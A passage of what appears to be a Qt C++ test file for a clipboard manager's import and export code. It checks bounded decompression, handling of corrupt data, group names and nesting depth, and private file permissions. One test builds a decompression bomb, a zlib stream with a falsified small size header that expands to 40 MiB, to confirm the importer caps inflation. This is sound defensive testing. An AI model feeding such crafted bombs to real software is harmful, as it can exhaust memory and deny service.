        QCOMPARE(file.write(fileBytes), qint64(fileBytes.size()));
        file.close();
    }

    ExportImportManager::CopyQPreview preview;
    QString error;
    QVERIFY(!ExportImportManager::previewCopyQFile(path, &preview, &error));
    QVERIFY(!error.isEmpty());

    const auto result = m_io->importCopyQFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);
    QVERIFY(!result.error.isEmpty());
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
}

void TestExportImport::copyQBoundsLyingSmallHeaderInflationAndSkipsNonRetained()
{
    // Writes a single-item CopyQ v4 export with explicit raw format entries
    // (mimeCompressed, compressFlag, payload) so tests control compression
    // and MIME keys that copyQWriteItem's uncompressed helper cannot express.
    struct RawFormat {
        QString mime;
        bool compressFlag;
        QByteArray payload;
    };
    const auto writeOneItemCpq = [this](const QString &name,
                                        const QList<RawFormat> &formats) {
        QByteArray tabBytes;
        {
            QDataStream tab(&tabBytes, QIODevice::WriteOnly);
            tab.setVersion(QDataStream::Qt_4_7);
            tab << qint32(1) << qint32(-2) << qint32(formats.size());
            for (const RawFormat &f : formats)
                tab << f.mime << f.compressFlag << f.payload;
        }
        const QString path = m_dir.filePath(name);
        QFile file(path);
        if (!file.open(QIODevice::WriteOnly | QIODevice::Truncate))
            return QString();
        QDataStream out(&file);
        out.setVersion(QDataStream::Qt_4_7);
        out << QByteArray("CopyQ v4");
        QVariantMap settings;
        settings.insert(QStringLiteral("tabs"), QStringList{QStringLiteral("Main")});
        out << settings;
        QVariantMap tabMap;
        tabMap.insert(QStringLiteral("name"), QStringLiteral("Main"));
        tabMap.insert(QStringLiteral("data"), tabBytes);
        out << tabMap;
        file.close();
        return out.status() == QDataStream::Ok ? path : QString();
    };

    // 1) Lying SMALL 4-byte header (16 bytes) over a zlib stream that expands
    // to 40 MiB: qUncompress ignores the header and expands all 40 MiB; the
    // hard-capped inflate must stop at the 32 MiB budget and skip the format.
    QByteArray comp;
    {
        const QByteArray raw(40 * 1024 * 1024, 'a');
        comp = qCompress(raw);
    }
    comp[0] = char(0);
    comp[1] = char(0);
    comp[2] = char(0);
    comp[3] = char(16);
    const QString bombPath = writeOneItemCpq(
        QStringLiteral("copyq-small-header-bomb.cpq"),
        {{copyQCompressMime(QStringLiteral("text/plain")), true, comp}});
    QVERIFY(!bombPath.isEmpty());

    QElapsedTimer timer;
    timer.start();
    const auto bombResult = m_io->importCopyQFile(bombPath, ExportImportManager::ImportMode::Merge);
    const qint64 bombMs = timer.elapsed();
    QVERIFY2(bombResult.ok, qPrintable(bombResult.error)); // item skipped cleanly
    QCOMPARE(bombResult.entriesImported, 0); // pre-fix qUncompress imported it!
    QCOMPARE(bombResult.entriesSkipped, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
    QVERIFY2(bombMs < 8000, qPrintable(QStringLiteral("bounded inflate took %1 ms").arg(bombMs)));

    // 2) A corrupt compressed body under a NON-retained MIME is read past on
    // the wire (stream stays in sync) without being decompressed or failing
    // an otherwise valid text/plain sibling item.
    QByteArray lyingCorrupt;
    lyingCorrupt.append(char(0));
    lyingCorrupt.append(char(0));
    lyingCorrupt.append(char(0));
    lyingCorrupt.append(char(4));
    lyingCorrupt += QByteArrayLiteral("definitely-not-zlib");
    const QString mixedPath = writeOneItemCpq(
        QStringLiteral("copyq-nonretained-junk.cpq"),
        {{copyQCompressMime(QStringLiteral("application/x-copyq-owner-window-title")),
          true, lyingCorrupt},
         {copyQCompressMime(QStringLiteral("text/plain")), false,
          QByteArrayLiteral("real entry text")}});
    QVERIFY(!mixedPath.isEmpty());
    const auto mixedResult = m_io->importCopyQFile(mixedPath, ExportImportManager::ImportMode::Merge);
    QVERIFY2(mixedResult.ok, qPrintable(mixedResult.error));
    QCOMPARE(mixedResult.entriesImported, 1);
    QCOMPARE(mixedResult.entriesSkipped, 0);
    const auto rows = m_storage->fetchAll(FilterSpec{});
    QCOMPARE(rows.size(), 1);
    ClipboardRecord storedFull;
    QVERIFY(m_storage->fetchFull(rows.first().id, &storedFull));
    QCOMPARE(storedFull.textData, QStringLiteral("real entry text"));
}

void TestExportImport::groupImportBoundedDepthAndSlashSafeNames()
{
    // 1) Names containing '/' must not collide with nested paths ("a/b" vs
    // "b" under "a"): distinct groups, memberships mapped to the right ones.
    QJsonObject entryA;
    entryA.insert(QStringLiteral("hash"), QStringLiteral("entry-for-slash-name"));
    entryA.insert(QStringLiteral("type"), QStringLiteral("text"));
    entryA.insert(QStringLiteral("text"), QStringLiteral("body slash"));
    entryA.insert(QStringLiteral("timestamp"), 10);
    QJsonObject entryB = entryA;
    entryB.insert(QStringLiteral("hash"), QStringLiteral("entry-for-child-b"));
    entryB.insert(QStringLiteral("text"), QStringLiteral("body nested"));

    auto groupObj = [](int id, int parentId, const char *name) {
        QJsonObject g;
        g.insert(QStringLiteral("id"), id);
        g.insert(QStringLiteral("parentId"), parentId);
        g.insert(QStringLiteral("name"), QString::fromLatin1(name));
        return g;
    };
    QJsonArray groups;
    groups.append(groupObj(1, 0, "a/b"));
    groups.append(groupObj(2, 0, "a"));
    groups.append(groupObj(3, 2, "b"));
    QJsonArray memberships;
    QJsonObject m1;
    m1.insert(QStringLiteral("entryHash"), QStringLiteral("entry-for-slash-name"));
    m1.insert(QStringLiteral("groupId"), 1);
    QJsonObject m2;
    m2.insert(QStringLiteral("entryHash"), QStringLiteral("entry-for-child-b"));
    m2.insert(QStringLiteral("groupId"), 3);
    memberships.append(m1);
    memberships.append(m2);

    QJsonObject root;
    root.insert(QStringLiteral("format"), ExportImportManager::exportFormatTag());
    root.insert(QStringLiteral("version"), ExportImportManager::exportFormatVersion());
    root.insert(QStringLiteral("groups"), groups);
    root.insert(QStringLiteral("entries"), QJsonArray{entryA, entryB});
    root.insert(QStringLiteral("memberships"), memberships);

    const QString slashPath = m_dir.filePath(QStringLiteral("groups-slash.json"));
    {
        QFile f(slashPath);
        QVERIFY(f.open(QIODevice::WriteOnly | QIODevice::Truncate));
        f.write(QJsonDocument(root).toJson(QJsonDocument::Compact));
        f.close();
    }
    const auto res = m_io->importFromFile(slashPath, ExportImportManager::ImportMode::Merge);
    QVERIFY2(res.ok, qPrintable(res.error));

    const QVector<BookmarkGroup> localGroups = m_bookmarks->groups();
    QCOMPARE(localGroups.size(), 3); // pre-fix path collision merged two -> 2
    const auto findLocal = [&localGroups](const QString &name, qint64 parentId) -> qint64 {
        for (const BookmarkGroup &g : localGroups)
            if (g.name == name && g.parentId == parentId)
                return g.id;
        return 0;
    };
    const qint64 slashGroupId = findLocal(QStringLiteral("a/b"), 0);
    const qint64 aGroupId = findLocal(QStringLiteral("a"), 0);
    const qint64 bGroupId = findLocal(QStringLiteral("b"), aGroupId);
    QVERIFY(slashGroupId > 0 && aGroupId > 0 && bGroupId > 0);
    QVERIFY(slashGroupId != aGroupId);

    qint64 entrySlashId = 0;
    qint64 entryChildId = 0;
    for (const ClipboardRecord &r : m_storage->fetchAll(FilterSpec{})) {
        if (r.hash == QByteArrayLiteral("entry-for-slash-name"))
            entrySlashId = r.id;
        else if (r.hash == QByteArrayLiteral("entry-for-child-b"))
            entryChildId = r.id;
    }
    QVERIFY(entrySlashId > 0 && entryChildId > 0);
    QCOMPARE(m_bookmarks->entryIdsForGroups(QSet<qint64>{slashGroupId}),
             QList<qint64>{entrySlashId});
    QCOMPARE(m_bookmarks->entryIdsForGroups(QSet<qint64>{bGroupId}),
             QList<qint64>{entryChildId});

    // 2) Deep parent chain (200 levels) is capped to <= 64 ancestors per
    // group with every group still imported (no group dropped, no stack blow).
    init();
    QJsonArray chain;
    for (int k = 1; k <= 200; ++k)
        chain.append(groupObj(k, k - 1, "chain-node"));
    // Give each node a unique name so sibling logic never conflates them.
    for (int i = 0; i < chain.size(); ++i) {
        QJsonObject g = chain.at(i).toObject();
        g.insert(QStringLiteral("name"), QStringLiteral("chain-%1").arg(i + 1));
        chain[i] = g;
    }
    QJsonObject deepRoot;
    deepRoot.insert(QStringLiteral("format"), ExportImportManager::exportFormatTag());
    deepRoot.insert(QStringLiteral("version"), ExportImportManager::exportFormatVersion());
    deepRoot.insert(QStringLiteral("groups"), chain);
    deepRoot.insert(QStringLiteral("entries"), QJsonArray{});
    const QString deepPath = m_dir.filePath(QStringLiteral("groups-deep.json"));
    {
        QFile f(deepPath);
        QVERIFY(f.open(QIODevice::WriteOnly | QIODevice::Truncate));
        f.write(QJsonDocument(deepRoot).toJson(QJsonDocument::Compact));
        f.close();
    }
    const auto deepRes = m_io->importFromFile(deepPath, ExportImportManager::ImportMode::Merge);
    QVERIFY2(deepRes.ok, qPrintable(deepRes.error));

    const QVector<BookmarkGroup> deepGroups = m_bookmarks->groups();
    QCOMPARE(deepGroups.size(), 200); // flattened, never dropped
    QHash<qint64, qint64> parentOf;
    for (const BookmarkGroup &g : deepGroups)
        parentOf.insert(g.id, g.parentId > 0 ? g.parentId : 0);
    int maxDepthEdges = 0;
    for (const BookmarkGroup &g : deepGroups) {
        int depth = 0;
        qint64 cur = parentOf.value(g.id, 0);
        while (cur != 0 && depth < 1000) {
            ++depth;
            cur = parentOf.value(cur, 0);
        }
        maxDepthEdges = qMax(maxDepthEdges, depth);
    }
    QVERIFY2(maxDepthEdges <= 64,
             qPrintable(QStringLiteral("imported group chain depth = %1 (max 64)")
                            .arg(maxDepthEdges)));
}

void TestExportImport::jsonImportCountsSkippedMissingHash()
{
    QJsonObject valid;
    valid.insert(QStringLiteral("hash"), QStringLiteral("valid-json-hash"));
    valid.insert(QStringLiteral("type"), QStringLiteral("text"));
    valid.insert(QStringLiteral("text"), QStringLiteral("kept text"));
    valid.insert(QStringLiteral("timestamp"), 100);
    QJsonObject missingHash = valid;
    missingHash.insert(QStringLiteral("hash"), QString());

    QJsonObject root;
    root.insert(QStringLiteral("format"), ExportImportManager::exportFormatTag());
    root.insert(QStringLiteral("version"), ExportImportManager::exportFormatVersion());
    root.insert(QStringLiteral("entries"), QJsonArray{valid, missingHash});
    const QString path = m_dir.filePath(QStringLiteral("json-missing-hash.json"));
    {
        QFile f(path);
        QVERIFY(f.open(QIODevice::WriteOnly | QIODevice::Truncate));
        f.write(QJsonDocument(root).toJson(QJsonDocument::Compact));
        f.close();
    }
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);
    QCOMPARE(result.entriesSkipped, 1); // missing-hash entry counted as skipped
    QCOMPARE(m_storage->stats().entryCount, qint64(1));
}

void TestExportImport::exportImagesWritesOwnerOnlyManifestAndFolder()
{
    const qint64 id = seedImage(m_storage, QByteArrayLiteral("img-perm"),
                                QByteArrayLiteral("PNG-PERM-BYTES"), 1700000000000,
                                QStringLiteral("camera"), false, false,
                                QStringLiteral("private window info"));
    QVERIFY(id > 0);
    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Selection;
    request.entryIds = {id};
    request.dir = m_dir.filePath(QStringLiteral("images-private-perms"));
    request.includeText = true; // manifest includes textData too
    const auto result = m_io->exportImages(request);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.files.size(), 1);

    const auto hasAnyGroupOrOtherBits = [](const QFile::Permissions &p) {
        const QFile::Permissions groupOther =
            QFile::ReadGroup | QFile::WriteGroup | QFile::ExeGroup
            | QFile::ReadOther | QFile::WriteOther | QFile::ExeOther;
        return (p & groupOther).toInt() != 0;
    };
    QVERIFY(!hasAnyGroupOrOtherBits(QFileInfo(request.dir).permissions()));
    QVERIFY(!hasAnyGroupOrOtherBits(QFileInfo(result.manifestPath).permissions()));
    QVERIFY(!hasAnyGroupOrOtherBits(QFileInfo(result.files.first()).permissions()));

    QFile manifest(result.manifestPath);
    QVERIFY(manifest.open(QIODevice::ReadOnly));
    const QByteArray manifestBytes = manifest.readAll();
    QVERIFY(manifestBytes.contains("private window info"));
}

QTEST_GUILESS_MAIN(TestExportImport)
#include "tst_exportimport.moc"
